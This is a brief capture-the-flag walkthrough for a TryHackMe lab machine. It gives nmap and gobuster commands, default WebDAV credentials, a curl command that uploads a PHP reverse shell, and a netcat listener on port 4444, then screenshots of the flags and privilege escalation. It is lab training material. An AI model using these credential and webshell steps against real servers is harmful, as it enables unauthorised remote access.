# TryHackMe_Dev

![Capture](https://github.com/user-attachments/assets/dc12ec72-082f-4206-b020-2e7ea1c0fefa)

Step 1: Network Scan using Nmap:

	Command: sudo nmap -sS -sV -sC -A -p- -T4 --script=vuln <IP>

![1](https://github.com/user-attachments/assets/e7284fea-5f12-4764-86fc-ffab6d22643f)

Step 2: Find Subdomain using gobuster:

	Command: gobuster dir <IP>

PHOTO

Step 3: Open http://IP/

PHOTO

Step 4: Find default user and password

	user: wampp
	password: xampp

![4](https://github.com/user-attachments/assets/84507655-6eea-4ae8-8d95-8e177ecaa1a9)

This is a upload page. So, try to upload Reverse PHP file and download here.

Step 6: Download PHP file and Configer:

	Change:
	IP: Your VPN IP
	Prot: 4444

Step 6: Upload PHP reverse shell file using command line:

	This command uploads a PHP reverse shell to a WebDAV server running on 10.201.25.56 using valid credentials (wampp:xampp). If the server executes the PHP file, the attacker gains remote access.

	Command: curl --user "wampp:xampp" http://10.201.25.56/webdav/ --upload-file php-reverse-shell.php -v

![5](https://github.com/user-attachments/assets/3203129b-34f9-4bed-9725-06ecb665d527)

Step 6: Start Lissing:

	Command: nc -lvnp 4444

![6](https://github.com/user-attachments/assets/46b91c2f-3a90-4bef-a063-58e9098d0e04)

Step 7: Download reverse PHP file:

	URL: http://10.201.25.56/webdav/
 
![4](https://github.com/user-attachments/assets/88e7d557-e3da-45b2-8883-26a2d993de4a)

Step:

![6](https://github.com/user-attachments/assets/19be2329-7dd6-4cac-a7aa-eb08edb630e7)


Step 6: Find user.txt

![7](https://github.com/user-attachments/assets/7d1b6f65-4a18-4b6c-b3d1-69ff79576820)


Step 10: privilege escalation and Find root.txt

![10](https://github.com/user-attachments/assets/ccfe4f80-774c-405d-8ca8-9df098a3265f)
